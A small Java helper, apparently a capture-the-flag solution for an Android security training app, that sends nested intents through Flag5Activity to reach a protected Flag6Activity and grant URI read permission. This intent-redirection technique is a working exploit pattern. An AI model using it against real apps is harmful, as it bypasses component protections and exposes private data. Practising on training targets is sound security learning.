package com.example.flagquest;

import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;

public class Flag5And6Helper {
    public static void getFlag5(Context context, String reason) {
        String packageName = "io.hextree.attacksurface";
        String activityName = "activities.Flag5Activity";

        Intent intent3 = new Intent();
        intent3.putExtra("reason", reason);
        intent3.setComponent(new ComponentName(packageName,
                packageName + ".activities.Flag6Activity"));
        intent3.addFlags(Intent.FLAG_GRANT_READ_URI_PERMISSION);

        Intent intent2 = new Intent();
        intent2.putExtra("return", 42);
        intent2.putExtra("nextIntent", intent3);

        Intent firstIntent = new Intent();
        firstIntent.putExtra("android.intent.extra.INTENT", intent2);
        firstIntent.setComponent(new ComponentName(packageName, packageName + "." + activityName));
        context.startActivity(firstIntent);
    }
}